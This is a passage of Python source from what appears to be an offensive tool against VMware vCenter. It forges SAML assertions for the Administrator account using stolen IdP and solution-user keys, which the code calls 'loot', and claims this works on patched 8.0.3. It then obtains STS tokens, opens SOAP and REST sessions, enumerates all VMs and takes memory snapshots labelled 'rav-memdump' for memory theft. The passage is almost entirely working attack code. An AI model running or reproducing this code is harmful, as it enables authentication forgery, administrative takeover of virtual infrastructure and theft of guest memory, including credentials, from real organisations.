        f'<saml2:Assertion'
        f' xmlns:saml2="urn:oasis:names:tc:SAML:2.0:assertion"'
        f' xmlns:xsd="http://www.w3.org/2001/XMLSchema"'
        f' xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"'
        f' ID="{assert_id}" IssueInstant="{now_s}" Version="2.0">'
        f'<saml2:Issuer Format="urn:oasis:names:tc:SAML:2.0:nameid-format:entity"'
        f'>https://{hostname}/websso/SAML2/Metadata/{domain}</saml2:Issuer>'
        f'<ds:Signature xmlns:ds="http://www.w3.org/2000/09/xmldsig#" Id="placeholder"/>'
        f'<saml2:Subject>'
        f'<saml2:NameID Format="http://schemas.xmlsoap.org/claims/UPN">{upn}</saml2:NameID>'
        f'<saml2:SubjectConfirmation Method="{subj_conf_method}">'
        f'{subj_conf_data}'
        f'</saml2:SubjectConfirmation>'
        f'</saml2:Subject>'
        f'<saml2:Conditions NotBefore="{before}" NotOnOrAfter="{after}">'
        f'<saml2:AudienceRestriction>'
        f'<saml2:Audience>{domain}</saml2:Audience>'
        f'</saml2:AudienceRestriction>'
        f'</saml2:Conditions>'
        f'<saml2:AuthnStatement AuthnInstant="{now_s}" SessionIndex="{assert_id}">'
        f'<saml2:AuthnContext>'
        f'<saml2:AuthnContextClassRef'
        f'>urn:oasis:names:tc:SAML:2.0:ac:classes:PasswordProtectedTransport</saml2:AuthnContextClassRef>'
        f'</saml2:AuthnContext>'
        f'</saml2:AuthnStatement>'
        f'<saml2:AttributeStatement>'
        f'<saml2:Attribute FriendlyName="userPrincipalName"'
        f' Name="http://schemas.xmlsoap.org/claims/UPN"'
        f' NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:uri">'
        f'<saml2:AttributeValue xsi:type="xsd:string">{upn}</saml2:AttributeValue>'
        f'</saml2:Attribute>'
        f'<saml2:Attribute FriendlyName="Groups"'
        f' Name="http://rsa.com/schemas/attr-names/2009/01/GroupIdentity"'
        f' NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:uri">'
        f'<saml2:AttributeValue xsi:type="xsd:string">{domain}\\Administrators</saml2:AttributeValue>'
        f'</saml2:Attribute>'
        f'<saml2:Attribute FriendlyName="Subject Type"'
        f' Name="http://vmware.com/schemas/attr-names/2011/07/isSolution"'
        f' NameFormat="urn:oasis:names:tc:SAML:2.0:attrname-format:uri">'
        f'<saml2:AttributeValue xsi:type="xsd:string">false</saml2:AttributeValue>'
        f'</saml2:Attribute>'
        f'</saml2:AttributeStatement>'
        f'</saml2:Assertion>'
    )

    root   = etree.fromstring(xml.encode(), parser=etree.XMLParser(remove_blank_text=True))
    signer = XMLSigner(c14n_algorithm='http://www.w3.org/2001/10/xml-exc-c14n#')
    signed = signer.sign(root, reference_uri=assert_id,
                         key=idp_key_pem,
                         cert=[c for c in [idp_cert_pem] if c])
    return etree.tostring(signed, encoding='unicode')


def _build_wstrust_actas_envelope(sol_key_pem: str, sol_cert_pem: str,
                                   domain: str, actas_xml: str) -> bytes:
    """WS-Trust Issue request with wst14:ActAs, authenticated via solution user cert."""
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import padding as _pad
    from cryptography.x509 import load_pem_x509_certificate
    etree = _need('lxml.etree', 'lxml')

    now         = datetime.now(timezone.utc)
    ts_created  = now.strftime('%Y-%m-%dT%H:%M:%SZ')
    ts_expires  = (now + timedelta(minutes=5)).strftime('%Y-%m-%dT%H:%M:%SZ')
    tok_expires = (now + timedelta(hours=24)).strftime('%Y-%m-%dT%H:%M:%SZ')

    cert_obj     = load_pem_x509_certificate(sol_cert_pem.encode())
    cert_der_b64 = base64.b64encode(
        cert_obj.public_bytes(serialization.Encoding.DER)).decode()

    env_xml = (
        f'<soap:Envelope'
        f' xmlns:soap="{_SOAP_NS}"'
        f' xmlns:wsse="{_WSS_SECEXT}"'
        f' xmlns:wsu="{_WSS_UTILITY}"'
        f' xmlns:ds="{_DS_NS}"'
        f' xmlns:wst="{_WST_NS}"'
        f' xmlns:wst14="{_WST14_NS}">'
        f'<soap:Header>'
        f'<wsse:Security soap:mustUnderstand="1">'
        f'<wsu:Timestamp wsu:Id="ts-0">'
        f'<wsu:Created>{ts_created}</wsu:Created>'
        f'<wsu:Expires>{ts_expires}</wsu:Expires>'
        f'</wsu:Timestamp>'
        f'<wsse:BinarySecurityToken'
        f' EncodingType="{_X509_ENC}"'
        f' ValueType="{_X509_VTYPE}"'
        f' wsu:Id="bst-0">{cert_der_b64}</wsse:BinarySecurityToken>'
        f'</wsse:Security>'
        f'</soap:Header>'
        f'<soap:Body wsu:Id="body-0">'
        f'<wst:RequestSecurityToken>'
        f'<wst:TokenType>urn:oasis:names:tc:SAML:2.0:assertion</wst:TokenType>'
        f'<wst:RequestType>http://docs.oasis-open.org/ws-sx/ws-trust/200512/Issue</wst:RequestType>'
        f'<wst:KeyType>http://docs.oasis-open.org/ws-sx/ws-trust/200512/Bearer</wst:KeyType>'
        f'<wst:Lifetime>'
        f'<wsu:Created>{ts_created}</wsu:Created>'
        f'<wsu:Expires>{tok_expires}</wsu:Expires>'
        f'</wst:Lifetime>'
        f'<wst:Renewing Allow="false" OK="false"/>'
        f'<wst:Delegatable>true</wst:Delegatable>'
        f'<wst14:ActAs>{actas_xml}</wst14:ActAs>'
        f'</wst:RequestSecurityToken>'
        f'</soap:Body>'
        f'</soap:Envelope>'
    )

    root      = etree.fromstring(env_xml.encode())
    ts_elem   = root.find(f'.//{{{_WSS_UTILITY}}}Timestamp')
    body_elem = root.find(f'{{{_SOAP_NS}}}Body')

    ts_digest   = _sha256_b64(_exc_c14n(ts_elem))
    body_digest = _sha256_b64(_exc_c14n(body_elem))

    si_xml = (
        f'<ds:SignedInfo xmlns:ds="{_DS_NS}">'
        f'<ds:CanonicalizationMethod Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/>'
        f'<ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/>'
        f'<ds:Reference URI="#ts-0">'
        f'<ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/></ds:Transforms>'
        f'<ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>'
        f'<ds:DigestValue>{ts_digest}</ds:DigestValue>'
        f'</ds:Reference>'
        f'<ds:Reference URI="#body-0">'
        f'<ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/></ds:Transforms>'
        f'<ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>'
        f'<ds:DigestValue>{body_digest}</ds:DigestValue>'
        f'</ds:Reference>'
        f'</ds:SignedInfo>'
    )
    si      = etree.fromstring(si_xml.encode())
    si_c14n = _exc_c14n(si)
    priv    = serialization.load_pem_private_key(sol_key_pem.encode(), password=None)
    sig_b64 = base64.b64encode(
        priv.sign(si_c14n, _pad.PKCS1v15(), hashes.SHA256())).decode()

    sig_xml = (
        f'<ds:Signature xmlns:ds="{_DS_NS}">'
        + si_xml
        + f'<ds:SignatureValue>{sig_b64}</ds:SignatureValue>'
        f'<ds:KeyInfo>'
        f'<wsse:SecurityTokenReference xmlns:wsse="{_WSS_SECEXT}">'
        f'<wsse:Reference URI="#bst-0" ValueType="{_X509_VTYPE}"/>'
        f'</wsse:SecurityTokenReference>'
        f'</ds:KeyInfo>'
        f'</ds:Signature>'
    )
    sig_elem = etree.fromstring(sig_xml.encode())
    security = root.find(f'.//{{{_WSS_SECEXT}}}Security')
    security.append(sig_elem)

    return etree.tostring(root, xml_declaration=True, encoding='UTF-8')


def sts_issue_actas_bearer_token(target: str,
                                  sol_key_pem: str, sol_cert_pem: str,
                                  hostname: str, domain: str,
                                  idp_key_pem: str, idp_cert_pem: str,
                                  target_user: str = 'Administrator',
                                  verbose: bool = False) -> str:
    """
    Obtain a REAL STS-issued SAML bearer token for target_user via ActAs delegation.

    Uses only extracted loot: vcsoluser.key/crt (authenticates the WS-Trust request)
    and the IdP signing key from data.mdb (signs the inner ActAs assertion).

    The STS validates the inner assertion signature (correct, since we use the real
    IdP key) and issues a NEW bearer token with a fresh AssertionID it registers.
    That token passes ACS back-channel validation on patched 8.0.3.

    Returns SAML assertion XML string, or None on failure.
    """
    import requests as req
    req.packages.urllib3.disable_warnings()
    etree = _need('lxml.etree', 'lxml')

    if verbose:
        print(f'[*] STS ActAs: forging HoK inner assertion for {target_user}@{domain.upper()}')
    inner_xml = _build_actas_inner_assertion(hostname, domain, idp_key_pem,
                                              idp_cert_pem, target_user,
                                              holder_cert_pem=sol_cert_pem)
    body = _build_wstrust_actas_envelope(sol_key_pem, sol_cert_pem, domain, inner_xml)

    for url in [
        f'https://{target}/sts/STSService/{domain}',
        f'https://{target}/sts/STSService',
    ]:
        try:
            r = req.post(
                url,
                data=body,
                headers={
                    'Content-Type': 'text/xml; charset=UTF-8',
                    'SOAPAction': 'http://docs.oasis-open.org/ws-sx/ws-trust/200512/RST/Issue',
                },
                verify=False,
                timeout=20,
            )
            if verbose:
                print(f'[v] STS ActAs POST {url} → HTTP {r.status_code}')
            if r.status_code not in (200, 202):
                if verbose:
                    print(f'[v] STS ActAs response: {r.text[:800]}')
                continue

            root = etree.fromstring(r.content)
            ns = {'wst': _WST_NS, 'saml2': 'urn:oasis:names:tc:SAML:2.0:assertion'}
            assertion = root.find('.//saml2:Assertion', ns)
            if assertion is None:
                assertion = root.find('.//{urn:oasis:names:tc:SAML:2.0:assertion}Assertion')
            if assertion is not None:
                xml_str = etree.tostring(assertion, encoding='unicode')
                if verbose:
                    print(f'[+] STS issued ActAs bearer token for {target_user}')
                return xml_str

            if verbose:
                print(f'[v] STS ActAs response (no assertion): {r.text[:800]}')
        except Exception as e:
            if verbose:
                print(f'[v] STS ActAs error ({url}): {e}')

    return None


def _build_wstrust_hok_envelope(key_pem: str, cert_pem: str, domain: str) -> bytes:
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import padding as _pad
    from cryptography.x509 import load_pem_x509_certificate
    etree = _need('lxml.etree', 'lxml')

    now         = datetime.now(timezone.utc)
    ts_created  = now.strftime('%Y-%m-%dT%H:%M:%SZ')
    ts_expires  = (now + timedelta(minutes=5)).strftime('%Y-%m-%dT%H:%M:%SZ')
    tok_expires = (now + timedelta(hours=1)).strftime('%Y-%m-%dT%H:%M:%SZ')

    cert_obj     = load_pem_x509_certificate(cert_pem.encode())
    cert_der_b64 = base64.b64encode(
        cert_obj.public_bytes(serialization.Encoding.DER)).decode()

    env_xml = (
        f'<soap:Envelope'
        f' xmlns:soap="{_SOAP_NS}"'
        f' xmlns:wsse="{_WSS_SECEXT}"'
        f' xmlns:wsu="{_WSS_UTILITY}"'
        f' xmlns:ds="{_DS_NS}"'
        f' xmlns:wst="{_WST_NS}">'
        f'<soap:Header>'
        f'<wsse:Security soap:mustUnderstand="1">'
        f'<wsu:Timestamp wsu:Id="ts-0">'
        f'<wsu:Created>{ts_created}</wsu:Created>'
        f'<wsu:Expires>{ts_expires}</wsu:Expires>'
        f'</wsu:Timestamp>'
        f'<wsse:BinarySecurityToken'
        f' EncodingType="{_X509_ENC}"'
        f' ValueType="{_X509_VTYPE}"'
        f' wsu:Id="bst-0">{cert_der_b64}</wsse:BinarySecurityToken>'
        f'</wsse:Security>'
        f'</soap:Header>'
        f'<soap:Body wsu:Id="body-0">'
        f'<wst:RequestSecurityToken>'
        f'<wst:TokenType>urn:oasis:names:tc:SAML:2.0:assertion</wst:TokenType>'
        f'<wst:RequestType>http://docs.oasis-open.org/ws-sx/ws-trust/200512/Issue</wst:RequestType>'
        f'<wst:KeyType>http://docs.oasis-open.org/ws-sx/ws-trust/200512/PublicKey</wst:KeyType>'
        f'<wst:Lifetime>'
        f'<wsu:Created>{ts_created}</wsu:Created>'
        f'<wsu:Expires>{tok_expires}</wsu:Expires>'
        f'</wst:Lifetime>'
        f'<wst:Renewing Allow="false" OK="false"/>'
        f'<wst:Delegatable>true</wst:Delegatable>'
        f'<wst:UseKey Sig="sig-0"/>'
        f'</wst:RequestSecurityToken>'
        f'</soap:Body>'
        f'</soap:Envelope>'
    )

    root      = etree.fromstring(env_xml.encode())
    ts_elem   = root.find(f'.//{{{_WSS_UTILITY}}}Timestamp')
    body_elem = root.find(f'{{{_SOAP_NS}}}Body')

    ts_digest   = _sha256_b64(_exc_c14n(ts_elem))
    body_digest = _sha256_b64(_exc_c14n(body_elem))

    si_xml = (
        f'<ds:SignedInfo xmlns:ds="{_DS_NS}">'
        f'<ds:CanonicalizationMethod Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/>'
        f'<ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/>'
        f'<ds:Reference URI="#ts-0">'
        f'<ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/></ds:Transforms>'
        f'<ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>'
        f'<ds:DigestValue>{ts_digest}</ds:DigestValue>'
        f'</ds:Reference>'
        f'<ds:Reference URI="#body-0">'
        f'<ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2001/10/xml-exc-c14n#"/></ds:Transforms>'
        f'<ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/>'
        f'<ds:DigestValue>{body_digest}</ds:DigestValue>'
        f'</ds:Reference>'
        f'</ds:SignedInfo>'
    )
    si      = etree.fromstring(si_xml.encode())
    si_c14n = _exc_c14n(si)
    priv    = serialization.load_pem_private_key(key_pem.encode(), password=None)
    sig_b64 = base64.b64encode(
        priv.sign(si_c14n, _pad.PKCS1v15(), hashes.SHA256())).decode()

    sig_xml = (
        f'<ds:Signature xmlns:ds="{_DS_NS}" Id="sig-0">'
        + si_xml
        + f'<ds:SignatureValue>{sig_b64}</ds:SignatureValue>'
        f'<ds:KeyInfo>'
        f'<wsse:SecurityTokenReference xmlns:wsse="{_WSS_SECEXT}">'
        f'<wsse:Reference URI="#bst-0" ValueType="{_X509_VTYPE}"/>'
        f'</wsse:SecurityTokenReference>'
        f'</ds:KeyInfo>'
        f'</ds:Signature>'
    )
    sig_elem = etree.fromstring(sig_xml.encode())
    security = root.find(f'.//{{{_WSS_SECEXT}}}Security')
    security.append(sig_elem)

    return etree.tostring(root, xml_declaration=True, encoding='UTF-8')


def sts_issue_hok_token(target: str, key_pem: str, cert_pem: str,
                         domain: str, verbose=False) -> str:
    import requests as req
    req.packages.urllib3.disable_warnings()
    etree = _need('lxml.etree', 'lxml')

    body = _build_wstrust_hok_envelope(key_pem, cert_pem, domain)

    for url in [
        f'https://{target}/sts/STSService/{domain}',
        f'https://{target}/sts/STSService',
    ]:
        try:
            r = req.post(url, data=body,
                          headers={
                              'Content-Type': 'text/xml; charset=UTF-8',
                              'SOAPAction': 'http://docs.oasis-open.org/ws-sx/ws-trust/200512/RST/Issue',
                          },
                          verify=False, timeout=20)
            if verbose:
                print(f'[v] STS HoK POST {url} → HTTP {r.status_code}')
            if r.status_code not in (200, 202):
                continue
            # Extract assertion from RAW bytes to preserve canonical form for
            # the embedded XML signature — re-serializing via lxml breaks it.
            raw = r.content
            start = raw.find(b'<saml2:Assertion ')
            if start == -1:
                start = raw.find(b'<Assertion ')
            if start != -1:
                end = raw.find(b'</saml2:Assertion>', start)
                if end == -1:
                    end = raw.find(b'</Assertion>', start)
                if end != -1:
                    end_tag = b'</saml2:Assertion>' if b'</saml2:Assertion>' in raw[end:end+20] else b'</Assertion>'
                    assertion_bytes = raw[start:end + len(end_tag)]
                    return assertion_bytes.decode('utf-8')
        except Exception as e:
            if verbose:
                print(f'[v] STS HoK error: {e}')

    return None


def acquire_rest_api_token(target: str, key_pem: str, cert_pem: str,
                            domain: str, verbose=False) -> str:
    import requests as req
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import padding as _pad
    req.packages.urllib3.disable_warnings()

    r0 = req.post(f'https://{target}/api/session', verify=False, timeout=10)
    if r0.status_code != 401:
        if verbose:
            print(f'[v] REST /api/session unexpected status: {r0.status_code}')
        return None

    www_auth = r0.headers.get('www-authenticate', '')
    # SIGN realm=<hex_nonce>,service=...,sts=...
    nonce_hex = None
    for part in www_auth.split(','):
        part = part.strip()
        if part.upper().startswith('SIGN REALM=') or part.upper().startswith('REALM='):
            nonce_hex = part.split('=', 1)[1].strip().strip('"')
            break
    if not nonce_hex:
        if verbose:
            print(f'[v] Could not parse SIGN realm from WWW-Authenticate: {www_auth}')
        return None
    nonce_bytes = bytes.fromhex(nonce_hex)

    saml_token = sts_issue_hok_token(target, key_pem, cert_pem, domain, verbose=verbose)
    if not saml_token:
        if verbose:
            print('[v] HoK token request failed')
        return None
    if verbose:
        print(f'[v] STS issued HoK SAML token ({len(saml_token)} chars)')

    saml_b64 = base64.b64encode(saml_token.encode('utf-8')).decode()

    priv    = serialization.load_pem_private_key(key_pem.encode(), password=None)
    sig_b64 = base64.b64encode(
        priv.sign(nonce_bytes, _pad.PKCS1v15(), hashes.SHA256())).decode()

    r = req.post(
        f'https://{target}/api/session',
        headers={
            'Authorization': f'SIGN token="{saml_b64}",signature="{sig_b64}"',
            'Content-Type': 'application/json',
        },
        data=b'',
        verify=False,
        timeout=20,
    )
    if verbose:
        print(f'[v] SIGN auth → HTTP {r.status_code}: {r.text[:300]}')

    if r.status_code in (200, 201):
        tok = r.text.strip('"')
        if tok:
            print('[+] REST API session acquired (HoK SIGN auth)')
            return tok

    return None


# ─── SOAP VIM session via LoginByToken ─────────────────────────────────────────

_LOGINBYTOKEN_TMPL = '''\
<?xml version="1.0" encoding="UTF-8"?>
<SOAP-ENV:Envelope
    xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/"
    xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
    xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <SOAP-ENV:Header>
    <wsse:Security xmlns:wsse="{wsse}" xmlns:wsu="{wsu}">
      {saml_assertion}
    </wsse:Security>
  </SOAP-ENV:Header>
  <SOAP-ENV:Body>
    <LoginByToken xmlns="{vim}">
      <_this type="SessionManager">SessionManager</_this>
    </LoginByToken>
  </SOAP-ENV:Body>
</SOAP-ENV:Envelope>'''.format(
    wsse=_WSS_SECEXT, wsu=_WSS_UTILITY, vim=_VIM_NS,
    saml_assertion='{saml_assertion}')


def loginbytoken_soap(target: str, saml_assertion_xml: str, verbose=False):
    import requests as req
    req.packages.urllib3.disable_warnings()

    body = _LOGINBYTOKEN_TMPL.replace('{saml_assertion}', saml_assertion_xml)
    try:
        r = req.post(
            f'https://{target}/sdk',
            data=body.encode('utf-8'),
            headers={
                'Content-Type': 'text/xml; charset=UTF-8',
                'SOAPAction': 'urn:vim25/8.0.3.0',
            },
            verify=False,
            timeout=20,
        )
        if verbose:
            print(f'[v] LoginByToken → HTTP {r.status_code}')
        if r.status_code == 200 and 'vmware_soap_session' in r.headers.get('Set-Cookie', ''):
            m = re.search(r'vmware_soap_session=([^;]+)', r.headers['Set-Cookie'])
            if m:
                if verbose: print('[+] VIM SOAP session established')
                return 'vmware_soap_session', m.group(1).strip('"')
        if verbose:
            print(f'[v] LoginByToken response: {r.text[:600]}')
    except Exception as e:
        if verbose:
            print(f'[v] LoginByToken error: {e}')
    return None, None


# ─── SOAP VM enumeration ────────────────────────────────────────────────────────

_RETRIEVE_VMS_SOAP = '''\
<?xml version="1.0" encoding="UTF-8"?>
<SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/"
    xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <SOAP-ENV:Body>
    <RetrievePropertiesEx xmlns="urn:vim25">
      <_this type="PropertyCollector">propertyCollector</_this>
      <specSet>
        <propSet>
          <type>VirtualMachine</type>
          <pathSet>name</pathSet>
          <pathSet>runtime.powerState</pathSet>
          <pathSet>config.hardware.numCPU</pathSet>
          <pathSet>config.hardware.memoryMB</pathSet>
          <pathSet>config.files.vmPathName</pathSet>
          <pathSet>runtime.host</pathSet>
          <pathSet>snapshot.rootSnapshotList</pathSet>
        </propSet>
        <objectSet>
          <obj type="Folder">group-d1</obj>
          <skip>false</skip>
          <selectSet xsi:type="TraversalSpec">
            <name>folders</name><type>Folder</type><path>childEntity</path><skip>false</skip>
            <selectSet><name>folders</name></selectSet>
            <selectSet xsi:type="TraversalSpec">
              <name>dcVm</name><type>Datacenter</type><path>vmFolder</path><skip>false</skip>
              <selectSet><name>folders</name></selectSet>
            </selectSet>
            <selectSet xsi:type="TraversalSpec">
              <name>crHost</name><type>ComputeResource</type><path>resourcePool</path><skip>false</skip>
              <selectSet xsi:type="TraversalSpec">
                <name>rpChildren</name><type>ResourcePool</type><path>resourcePool</path><skip>false</skip>
                <selectSet><name>rpChildren</name></selectSet>
                <selectSet><name>rpVm</name></selectSet>
              </selectSet>
              <selectSet xsi:type="TraversalSpec">
                <name>rpVm</name><type>ResourcePool</type><path>vm</path><skip>false</skip>
              </selectSet>
            </selectSet>
          </selectSet>
        </objectSet>
      </specSet>
      <options/>
    </RetrievePropertiesEx>
  </SOAP-ENV:Body>
</SOAP-ENV:Envelope>'''


_CONTINUE_RETRIEVE_SOAP = '''\
<?xml version="1.0" encoding="UTF-8"?>
<SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/">
  <SOAP-ENV:Body>
    <ContinueRetrievePropertiesEx xmlns="urn:vim25">
      <_this type="PropertyCollector">propertyCollector</_this>
      <token>{token}</token>
    </ContinueRetrievePropertiesEx>
  </SOAP-ENV:Body>
</SOAP-ENV:Envelope>'''


def _walk_snap_tree(el, ns: dict, out: dict) -> None:
    snap_id = el.findtext('v:id', namespaces=ns)
    name    = el.findtext('v:name', namespaces=ns)
    ct_str  = el.findtext('v:createTime', namespaces=ns)
    if snap_id and name:
        ct = None
        if ct_str:
            try:
                ct = datetime.strptime(ct_str[:19], '%Y-%m-%dT%H:%M:%S').replace(tzinfo=timezone.utc)
            except ValueError:
                pass
        out[int(snap_id)] = {'name': name, 'create_time': ct}
    for child in el.findall('v:childSnapshotList', ns):
        _walk_snap_tree(child, ns, out)


def _parse_vm_objects(root, ns: dict) -> list:
    """Extract VM dicts from a RetrievePropertiesEx / ContinueRetrievePropertiesEx response."""
    vms = []
    for obj in root.findall('.//v:returnval/v:objects', ns):
        vm = {'vm': '', 'name': '', 'power_state': '', 'numCPU': '',
              'memMB': '', 'vmPath': '', 'snapshots': {}}
        ref = obj.find('v:obj', ns)
        if ref is not None:
            vm['vm'] = ref.text or ''
        for prop in obj.findall('v:propSet', ns):
            pname = prop.findtext('v:name', default='', namespaces=ns)
            val   = prop.findtext('v:val', default='', namespaces=ns)
            if pname == 'name':
                vm['name'] = val
            elif pname == 'runtime.powerState':
                vm['power_state'] = val
            elif pname == 'config.hardware.numCPU':
                vm['numCPU'] = val
            elif pname == 'config.hardware.memoryMB':
                vm['memMB'] = val
            elif pname == 'config.files.vmPathName':
                vm['vmPath'] = val
            elif pname == 'runtime.host':
                val_el = prop.find('v:val', ns)
                if val_el is not None and val_el.text:
                    vm['hostMoRef'] = val_el.text.strip()
            elif pname == 'snapshot.rootSnapshotList':
                snaps  = {}
                val_el = prop.find('v:val', ns)
                if val_el is not None:
                    for tree in val_el.findall('v:VirtualMachineSnapshotTree', ns):
                        _walk_snap_tree(tree, ns, snaps)
                vm['snapshots'] = snaps
        vms.append(vm)
    return vms


def soap_list_vms(target: str, vim_cookie: str, verbose=False) -> list:
    """Enumerate all VMs via SOAP PropertyCollector, following continuation tokens."""
    import requests as req
    req.packages.urllib3.disable_warnings()
    etree = _need('lxml.etree', 'lxml')

    hdrs = {
        'Content-Type': 'text/xml; charset=UTF-8',
        'SOAPAction': 'urn:vim25/8.0.3.0',
        'Cookie': f'vmware_soap_session={vim_cookie}',
    }
    ns  = {'v': _VIM_NS}
    vms = []

    try:
        r = req.post(f'https://{target}/sdk', data=_RETRIEVE_VMS_SOAP.encode(),
                     headers=hdrs, verify=False, timeout=30)
        if r.status_code != 200:
            if verbose:
                print(f'[v] SOAP VM list HTTP {r.status_code}: {r.text[:300]}')
            return []

        root  = etree.fromstring(r.content)
        vms  += _parse_vm_objects(root, ns)
        token = (root.findtext('.//v:returnval/v:token', namespaces=ns) or '').strip()

        while token:
            if verbose:
                print(f'[v] SOAP VM list: fetching next page (token={token[:20]}…, {len(vms)} so far)')
            body = _CONTINUE_RETRIEVE_SOAP.format(token=token).encode()
            r    = req.post(f'https://{target}/sdk', data=body,
                            headers=hdrs, verify=False, timeout=30)
            if r.status_code != 200:
                if verbose:
                    print(f'[v] ContinueRetrieve HTTP {r.status_code}: {r.text[:300]}')
                break
            root  = etree.fromstring(r.content)
            vms  += _parse_vm_objects(root, ns)
            token = (root.findtext('.//v:returnval/v:token', namespaces=ns) or '').strip()

        return vms
    except Exception as e:
        if verbose:
            print(f'[v] SOAP VM list error: {e}')
        return []


# ─── SOAP snapshot creation ─────────────────────────────────────────────────────

_CREATE_SNAP_TMPL = '''\
<?xml version="1.0" encoding="UTF-8"?>
<SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/">
  <SOAP-ENV:Body>
    <CreateSnapshot_Task xmlns="urn:vim25">
      <_this type="VirtualMachine">{vm_moref}</_this>
      <name>rav-memdump</name>
      <description>rent-a-vcenter memory snapshot</description>
      <memory>true</memory>
      <quiesce>false</quiesce>
    </CreateSnapshot_Task>
  </SOAP-ENV:Body>
</SOAP-ENV:Envelope>'''


def soap_wait_for_task(target: str, vim_cookie: str, task_moref: str,
                       timeout: int = 300, verbose=False) -> bool:
    """Poll a task until it reaches state success or error. Returns True on success."""
    import requests as req
    req.packages.urllib3.disable_warnings()
    etree = _need('lxml.etree', 'lxml')

    body = f'''<?xml version="1.0" encoding="UTF-8"?>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                  xmlns:vim25="urn:vim25">
  <soapenv:Body>
    <vim25:RetrieveProperties>
      <vim25:_this type="PropertyCollector">propertyCollector</vim25:_this>
      <vim25:specSet>
        <vim25:propSet>
          <vim25:type>Task</vim25:type>
          <vim25:pathSet>info.state</vim25:pathSet>
          <vim25:pathSet>info.progress</vim25:pathSet>
          <vim25:pathSet>info.error</vim25:pathSet>
        </vim25:propSet>
        <vim25:objectSet>
          <vim25:obj type="Task">{task_moref}</vim25:obj>
          <vim25:skip>false</vim25:skip>
        </vim25:objectSet>
      </vim25:specSet>
    </vim25:RetrieveProperties>
  </soapenv:Body>
</soapenv:Envelope>'''

    hdrs = {
        'Content-Type': 'text/xml; charset=UTF-8',
        'SOAPAction': 'urn:vim25/8.0.3.0',
        'Cookie': f'vmware_soap_session={vim_cookie}',
    }
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            r = req.post(f'https://{target}/sdk', data=body.encode(),
                         headers=hdrs, verify=False, timeout=15)
            if r.status_code == 200:
                root  = etree.fromstring(r.content)
                state, prog, err_msg = '', '', ''
                for ps in root.findall('.//{urn:vim25}propSet'):
                    name = ps.findtext('{urn:vim25}name')
                    val  = ps.findtext('{urn:vim25}val') or ''
                    if name == 'info.state':
                        state = val
                    elif name == 'info.progress':
                        prog = val
                    elif name == 'info.error':
                        val_el = ps.find('{urn:vim25}val')
                        if val_el is not None:
                            err_msg = (val_el.findtext('{urn:vim25}localizedMessage')
                                       or val_el.findtext('localizedMessage') or '')
                if state == 'success':
                    print()
                    return True
                if state == 'error':
                    print(f'\n[-] Task {task_moref} failed')
                    if err_msg:
                        print(f'    Reason: {err_msg}')
                    return False
                print(f'\r    Snapshot progress: {prog or "?"}%  ', end='', flush=True)
        except Exception as e:
            if verbose:
                print(f'\n[v] Task poll error: {e}')
        time.sleep(5)
    print(f'\n[-] Timed out waiting for task {task_moref}')
    return False


def soap_get_datacenter_names(target: str, vim_cookie: str) -> list:
    """Return datacenter names from vCenter inventory via SOAP PropertyCollector."""
    import requests as req
    req.packages.urllib3.disable_warnings()
    etree = _need('lxml.etree', 'lxml')
    body = '''<?xml version="1.0" encoding="UTF-8"?>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
                  xmlns:vim25="urn:vim25"
                  xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <soapenv:Body>
    <vim25:RetrieveProperties>
      <vim25:_this type="PropertyCollector">propertyCollector</vim25:_this>
      <vim25:specSet>
        <vim25:propSet>
          <vim25:type>Datacenter</vim25:type>
          <vim25:pathSet>name</vim25:pathSet>
        </vim25:propSet>
        <vim25:objectSet>
          <vim25:obj type="Folder">group-d1</vim25:obj>
          <vim25:skip>true</vim25:skip>
          <vim25:selectSet xsi:type="vim25:TraversalSpec">
            <vim25:type>Folder</vim25:type>
            <vim25:path>childEntity</vim25:path>
            <vim25:skip>false</vim25:skip>
          </vim25:selectSet>
        </vim25:objectSet>
      </vim25:specSet>
    </vim25:RetrieveProperties>
  </soapenv:Body>
</soapenv:Envelope>'''
    try:
        r = req.post(f'https://{target}/sdk', data=body.encode(),
                     headers={'Content-Type': 'text/xml; charset=UTF-8',
                               'SOAPAction': 'urn:vim25/8.0.3.0',
                               'Cookie': f'vmware_soap_session={vim_cookie}'},
                     verify=False, timeout=10)
        if r.status_code == 200:
            root = etree.fromstring(r.content)
            names = []
            for ps in root.findall('.//{urn:vim25}propSet'):
                if ps.findtext('{urn:vim25}name') == 'name':
                    v = ps.findtext('{urn:vim25}val')
                    if v:
                        names.append(v)
            return names
    except Exception:
        pass
    return []


def soap_get_disconnected_hosts(target: str, vim_cookie: str) -> list:
